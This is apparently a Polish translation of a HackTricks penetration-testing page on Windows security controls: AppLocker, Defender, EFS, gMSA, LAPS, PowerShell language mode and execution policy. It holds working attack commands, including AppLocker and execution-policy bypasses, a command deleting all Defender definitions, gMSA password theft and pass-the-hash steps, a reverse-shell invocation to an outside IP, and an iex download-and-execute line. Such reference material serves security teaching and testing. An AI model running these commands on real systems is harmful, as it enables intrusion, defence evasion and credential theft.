# <span class="translation-source-anchor" id="windows-security-controls"></span>Mechanizmy zabezpieczeń systemu Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Zasady AppLocker

Biała lista aplikacji to lista zatwierdzonych programów lub plików wykonywalnych, które mogą znajdować się w systemie i być w nim uruchamiane. Jej celem jest ochrona środowiska przed szkodliwym złośliwym oprogramowaniem i niezatwierdzonymi programami, które nie odpowiadają konkretnym potrzebom biznesowym organizacji.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) to **rozwiązanie firmy Microsoft do tworzenia białych list aplikacji** , które zapewnia administratorom systemu kontrolę nad tym, **które aplikacje i pliki mogą uruchamiać użytkownicy**. Zapewnia **szczegółową kontrolę** nad plikami wykonywalnymi, skryptami, plikami instalatora systemu Windows, bibliotekami DLL, aplikacjami w pakietach i instalatorami aplikacji w pakietach.\
Organizacje często **blokują cmd.exe i PowerShell.exe** oraz dostęp do zapisu w określonych katalogach, **ale można to wszystko obejść**.

### <span class="translation-source-anchor" id="check"></span>Kontrola

Sprawdź, które pliki/rozszerzenia są na czarnej/białej liście:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Ta ścieżka w rejestrze zawiera konfiguracje i zasady stosowane przez AppLocker, umożliwiając sprawdzenie aktualnego zestawu reguł wymuszanych w systemie:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Obejście zabezpieczeń

- Przydatne **foldery z prawem zapisu** do obejścia zasad AppLocker: jeśli AppLocker zezwala na uruchamianie dowolnych plików w lokalizacji `C:\Windows\System32` lub `C:\Windows`, istnieją **foldery z prawem zapisu** , których można użyć, aby **obejść te zasady**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Często **zaufane** pliki binarne [**„LOLBAS”**](https://lolbas-project.github.io/) również mogą być przydatne do obejścia AppLocker.
- **Można również obejść nieprecyzyjnie napisane reguły**
  - Na przykład **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** można utworzyć **folder o nazwie `allowed`** w dowolnym miejscu, a uruchamianie plików z niego będzie dozwolone.
  - Organizacje często skupiają się również na **blokowaniu pliku wykonywalnego `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, ale zapominają o **innych** [**lokalizacjach plików wykonywalnych PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), takich jak `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` lub `PowerShell_ISE.exe`.
- **Wymuszanie reguł dotyczących bibliotek DLL jest bardzo rzadko włączane** ze względu na dodatkowe obciążenie systemu i zakres testów niezbędnych do upewnienia się, że nic nie przestanie działać. Dlatego wykorzystanie **bibliotek DLL jako backdoorów pomoże obejść AppLocker**.
- Możesz użyć [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) lub [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), aby **uruchamiać kod PowerShell** w dowolnym procesie i obejść AppLocker. Więcej informacji: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Przechowywanie poświadczeń

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Menedżer kont zabezpieczeń (SAM)

Lokalne poświadczenia znajdują się w tym pliku, a hasła są przechowywane w postaci skrótów.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Lokalny urząd zabezpieczeń (LSA) — LSASS

**Dane uwierzytelniające** (zahaszowane) są **zapisywane** w **pamięci** tego podsystemu na potrzeby logowania jednokrotnego (SSO).\
**LSA** zarządza lokalnymi **zasadami zabezpieczeń** (zasadami dotyczącymi haseł, uprawnieniami użytkowników...), **uwierzytelnianiem**, **tokenami dostępu**...\
LSA będzie **sprawdzać** podane dane uwierzytelniające w pliku **SAM** (w przypadku logowania lokalnego) oraz **komunikować się** z **kontrolerem domeny** , aby uwierzytelnić użytkownika domeny.

**Dane uwierzytelniające** są **zapisywane** w **procesie LSASS**: bilety Kerberos, skróty NT i LM oraz łatwe do odszyfrowania hasła.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Sekrety LSA

LSA może zapisywać na dysku niektóre dane uwierzytelniające:

- Hasło konta komputera w usłudze Active Directory (niedostępny kontroler domeny).
- Hasła kont usług systemu Windows
- Hasła do zadań zaplanowanych
- Inne (hasła aplikacji IIS...)

### NTDS.dit

To baza danych usługi Active Directory. Występuje wyłącznie na kontrolerach domeny.

## <span class="translation-source-anchor" id="defender"></span>Obrońca

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) to program antywirusowy dostępny w systemach Windows 10 i Windows 11 oraz w wersjach systemu Windows Server. **Blokuje** popularne narzędzia do testów penetracyjnych, takie jak **`WinPEAS`**. Istnieją jednak sposoby na **obejście tych zabezpieczeń**.

### <span class="translation-source-anchor" id="check-1"></span>Kontrola

Aby sprawdzić **stan** programu **Defender** , możesz uruchomić polecenie cmdlet programu PowerShell **`Get-MpComputerStatus`** (sprawdź wartość **`RealTimeProtectionEnabled`** , aby ustalić, czy ochrona jest aktywna):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Możesz też uruchomić następujące polecenie, aby go wyliczyć:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>System szyfrowania plików (EFS)

EFS zabezpiecza pliki za pomocą szyfrowania z użyciem **klucza symetrycznego** , znanego jako **klucz szyfrowania pliku (FEK)**. Klucz ten jest szyfrowany **kluczem publicznym** użytkownika i przechowywany w **alternatywnym strumieniu danych** $EFS zaszyfrowanego pliku. Gdy konieczne jest odszyfrowanie, odpowiadający mu **klucz prywatny** certyfikatu cyfrowego użytkownika służy do odszyfrowania FEK ze strumienia $EFS. Więcej informacji znajdziesz [tutaj](https://en.wikipedia.org/wiki/Encrypting_File_System).

**Scenariusze odszyfrowywania bez inicjatywy użytkownika** obejmują:

- Gdy pliki lub foldery są przenoszone do systemu plików, który nie obsługuje EFS, takiego jak [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), są automatycznie odszyfrowywane.
- Zaszyfrowane pliki wysyłane przez sieć za pomocą protokołu SMB/CIFS są odszyfrowywane przed przesłaniem.

Ta metoda szyfrowania zapewnia właścicielowi **przejrzysty dostęp** do zaszyfrowanych plików. Jednak samo zmienienie hasła właściciela i zalogowanie się nie umożliwi odszyfrowania.

**Najważniejsze informacje**:

- EFS używa symetrycznego klucza FEK, zaszyfrowanego kluczem publicznym użytkownika.
- Do odszyfrowania klucza FEK używa się klucza prywatnego użytkownika.
- Automatyczne odszyfrowanie następuje w określonych warunkach, na przykład podczas kopiowania do systemu FAT32 lub przesyłania przez sieć.
- Właściciel może uzyskać dostęp do zaszyfrowanych plików bez wykonywania dodatkowych czynności.

### <span class="translation-source-anchor" id="check-efs-info"></span>Sprawdzanie informacji o EFS

Sprawdź, czy **użytkownik** **korzystał** z tej **usługi** , sprawdzając, czy istnieje ta ścieżka:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Sprawdź, **kto** ma **dostęp** do pliku, używając polecenia cipher /c \<file>\
Możesz także użyć poleceń `cipher /e` i `cipher /d` w folderze, aby **zaszyfrować** i **odszyfrować** wszystkie pliki

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Odszyfrowywanie plików EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Działanie jako SYSTEM

Ta metoda wymaga, aby **użytkownik będący celem** **uruchamiał** **proces** na hoście. Jeśli tak jest, podczas sesji `meterpreter` możesz podszyć się pod token procesu użytkownika (`impersonate_token` z `incognito`). Możesz też po prostu `migrate` do procesu użytkownika.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Znajomość hasła użytkownika

Dokumentacja Mimikatz opisuje, jak zaimportować certyfikat i klucz prywatny użytkownika oraz odszyfrować pliki chronione przez EFS, gdy znane jest hasło.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Zarządzane grupowo konta usług (gMSA)

Firma Microsoft opracowała **zarządzane grupowo konta usług (gMSA)** , aby uprościć zarządzanie kontami usług w infrastrukturach IT. W przeciwieństwie do tradycyjnych kont usług, dla których często włączone jest ustawienie „**Hasło nigdy nie wygasa**”, gMSA oferują bezpieczniejsze i łatwiejsze w zarządzaniu rozwiązanie:

- **Automatyczne zarządzanie hasłami**: gMSA używają złożonego hasła o długości 240 znaków, które zmienia się automatycznie zgodnie z zasadami domeny lub komputera. Procesem tym zarządza usługa dystrybucji kluczy firmy Microsoft (KDC), dzięki czemu nie trzeba ręcznie aktualizować haseł.
- **Większe bezpieczeństwo**: tych kont nie można zablokować ani używać do logowania interaktywnego, co zwiększa ich bezpieczeństwo.
- **Obsługa wielu hostów**: konta gMSA mogą być współdzielone przez wiele hostów, dzięki czemu idealnie nadają się do usług działających na wielu serwerach.
- **Możliwość uruchamiania zaplanowanych zadań**: W przeciwieństwie do zarządzanych kont usług gMSA obsługują uruchamianie zaplanowanych zadań.
- **Uproszczone zarządzanie nazwami SPN**: Gdy zmieniają się dane sAMAccount komputera lub jego nazwa DNS, system automatycznie aktualizuje nazwę SPN (Service Principal Name), co upraszcza zarządzanie SPN.

Hasła gMSA są przechowywane we właściwości LDAP _**msDS-ManagedPassword**_ i automatycznie resetowane co 30 dni przez kontrolery domeny (DC). To hasło, czyli zaszyfrowany blok danych znany jako [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), mogą pobrać wyłącznie upoważnieni administratorzy oraz serwery, na których zainstalowano gMSA, co zapewnia bezpieczne środowisko. Aby uzyskać dostęp do tych informacji, wymagane jest bezpieczne połączenie, takie jak LDAPS, lub uwierzytelnienie połączenia za pomocą „Sealing & Secure”.

![Przekazywanie uwierzytelniania NTLM w celu pobrania hasła gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Możesz odczytać to hasło za pomocą [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Więcej informacji znajdziesz w zarchiwizowanym oryginalnym opracowaniu**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

To samo opracowanie wyjaśnia, jak **atak typu NTLM relay** może pozyskać **hasło gMSA** , gdy przekazywana tożsamość ma uprawnienia do odczytu atrybutu `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Wykorzystanie łańcuchowania ACL do odczytu hasła zarządzanego gMSA (GenericAll -> ReadGMSAPassword)

W wielu środowiskach użytkownicy z niskimi uprawnieniami mogą uzyskać dostęp do sekretów gMSA bez naruszania kontrolera domeny, wykorzystując błędnie skonfigurowane listy ACL obiektów:<sup>[[3]](#references)</sup>

- Grupa, nad którą możesz przejąć kontrolę (np. za pomocą GenericAll/GenericWrite), otrzymuje uprawnienie `ReadGMSAPassword` do obiektu gMSA.
- Dodając siebie do tej grupy, uzyskujesz prawo do odczytu bloku `msDS-ManagedPassword` obiektu gMSA przez LDAP i wyprowadzenia użytecznych danych uwierzytelniających NTLM.

Typowy przebieg:

1) Znajdź ścieżkę w BloodHound i oznacz swoje przejęte tożsamości jako Owned. Szukaj krawędzi takich jak:
   - GroupA ma uprawnienie GenericAll do GroupB; GroupB ma uprawnienie ReadGMSAPassword do gMSA

2) Dodaj siebie do pośredniej grupy, nad którą masz kontrolę (przykład z użyciem bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Odczytaj zarządzane hasło gMSA przez LDAP i wyprowadź skrót NTLM. NetExec automatyzuje pobieranie `msDS-ManagedPassword` oraz konwersję do formatu NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Uwierzytelnij się jako gMSA przy użyciu skrótu NTLM (nie potrzebujesz hasła w postaci jawnego tekstu). Jeśli konto należy do grupy Remote Management Users, WinRM będzie działać bezpośrednio:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- Odczyt `msDS-ManagedPassword` przez LDAP wymaga uszczelnienia połączenia (np. LDAPS lub podpisywania i uszczelniania). Narzędzia obsługują to automatycznie.
- Kontom gMSA często przyznaje się lokalne uprawnienia, takie jak dostęp przez WinRM; sprawdź członkostwo w grupach (np. Remote Management Users), aby zaplanować ruch boczny.
- Jeśli potrzebujesz tylko bloku danych, aby samodzielnie obliczyć skrót NTLM, zapoznaj się ze strukturą MSDS-MANAGEDPASSWORD_BLOB.

Inną ścieżką wykorzystującą ACL jest przyznanie uprawnień do zapisu samego obiektu gMSA. `msDS-GroupMSAMembership` to deskryptor zabezpieczeń służący do określenia, które tożsamości mogą pobierać zarządzane hasło. Jego identyfikator GUID schematu to `888eedd6-ce04-df40-b462-b8a50e41ba38`. Dokładny wpis ACE `WriteProperty` dla tego atrybutu, przyznany grupie, nad którą masz kontrolę, może być sposobem na zmianę listy czytelników; nie oznacza to jednak, że grupa jest już na niej wymieniona jako czytelnik. Zanim uznasz tę ścieżkę za możliwą do wykorzystania, sprawdź pełną listę DACL, wpisy ACE typu deny i dziedziczone ACE oraz efektywne uprawnienia. Po dodaniu do grupy trzeba też odświeżyć token/sesję, zanim podejmiesz próbę odczytu hasła.<sup>[[7]](#references)</sup>



## LAPS

**Local Administrator Password Solution (LAPS)**, dostępne do pobrania z witryny [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), umożliwia zarządzanie hasłami lokalnego konta Administratora. Hasła te są **losowe**, unikatowe i **regularnie zmieniane**, a ich kopie są przechowywane centralnie w usłudze Active Directory. Dostęp do tych haseł jest ograniczony za pomocą list ACL do upoważnionych użytkowników. Po przyznaniu wystarczających uprawnień można odczytywać hasła lokalnego administratora.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Tryb języka ograniczonego PS

Tryb języka ograniczonego PowerShell [**Constrained Language Mode**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **blokuje wiele funkcji** potrzebnych do efektywnego korzystania z PowerShell, takich jak obiekty COM, dopuszcza tylko zatwierdzone typy .NET, a także blokuje przepływy pracy oparte na XAML, klasy PowerShell i inne elementy.

### <span class="translation-source-anchor" id="check-2"></span>**Sprawdź**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Obejście zabezpieczeń

```bash
#Easy bypass
Powershell -version 2
```

W aktualnych wersjach systemu Windows to obejście już nie działa, ale możesz użyć [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Do skompilowania może być konieczne**  **** _**dodanie odwołania**_ -> _Przeglądaj_ ->_Przeglądaj_ -> dodaj `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` i **zmień projekt na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Bezpośrednie obejście:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka zwrotna:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Możesz użyć [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) lub [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), aby **wykonać kod PowerShell** w dowolnym procesie i ominąć tryb ograniczony. Więcej informacji: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Zasady wykonywania PS

Domyślnie są ustawione na **restricted.** Główne sposoby obejścia tych zasad:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Więcej informacji znajdziesz [tutaj](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfejs dostawcy obsługi zabezpieczeń (SSPI)

To interfejs API, którego można użyć do uwierzytelniania użytkowników.

SSPI wybiera odpowiedni protokół uwierzytelniania dla dwóch komunikujących się komputerów, preferując Kerberos, gdy jest dostępny. Protokoły te są implementowane przez dostawców obsługi zabezpieczeń (SSP), instalowanych w systemie Windows jako biblioteki DLL; oba urządzenia muszą obsługiwać wynegocjowanego dostawcę.

### <span class="translation-source-anchor" id="main-ssps"></span>Główne SSP

- **Kerberos**: preferowany
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** i **NTLMv2**: ze względu na zgodność
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: serwery WWW i LDAP, hasło w postaci skrótu MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL i TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: służy do negocjowania używanego protokołu (Kerberos lub NTLM; domyślnie Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Negocjacja może oferować kilka metod albo tylko jedną.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — Kontrola konta użytkownika

[Kontrola konta użytkownika (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) to funkcja, która umożliwia **wyświetlanie monitu o zgodę na działania wymagające podwyższonych uprawnień**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Przekazywanie uwierzytelniania dla gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA przez łańcuch uprawnień do WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – omijanie AppLocker i trybu języka ograniczonego programu PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 sposobów na ominięcie zasad wykonywania programu PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [poradnik ~ odszyfrowywanie plików EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - atrybut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
